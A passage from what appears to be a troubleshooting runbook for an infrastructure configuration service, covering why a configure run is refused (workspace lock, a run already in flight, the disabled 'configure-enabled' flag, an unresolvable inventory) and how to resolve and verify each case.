- The retry's targeted set is the outstanding hosts, not the whole inventory.
- The Hosts tab for the retry shows no host in the "not reached" state.

---

## A configure was refused before it started

### Symptoms

One of:

- `409` — `this workspace is locked, so it will not be configured — a configure changes real hosts, and the lock means nothing touches this workspace. Unlock it to configure.`
- `409` — another run is already in flight on this workspace.
- `422` — the workspace does not have `configure-enabled` set.
- `422`/`503` — the inventory could not be resolved, naming the offending file.

### Diagnosis

1. **A locked workspace refuses a configure outright**, at creation rather than at
   the dispatcher, so the caller is told immediately instead of watching a run
   stall. The lock is the manual/CLI state lock.
2. **One mutating run at a time, per workspace.** A configure holds the
   workspace's mutating slot exactly as an apply does, and vice versa.
3. **`configure-enabled` is off by default.** A workspace that has never been
   turned on has nothing to refuse politely — turn it on first.
4. **An unresolvable inventory refuses the run rather than dispatching a Job that
   would fail inside the phase.** The message names the file. A frequent cause is a
   playbook sitting inside the configure root with no `inventory-paths` set, so the
   whole directory is read as inventory and the playbook is parsed as one.

### Resolution

- Unlock the workspace, or wait for the in-flight run.
- Set `configure-enabled`.
- Set `inventory-paths` explicitly, or move the inventory into a subdirectory of
  the configure root.

### Verification

- The create call returns `201` and the run reaches `configuring`.
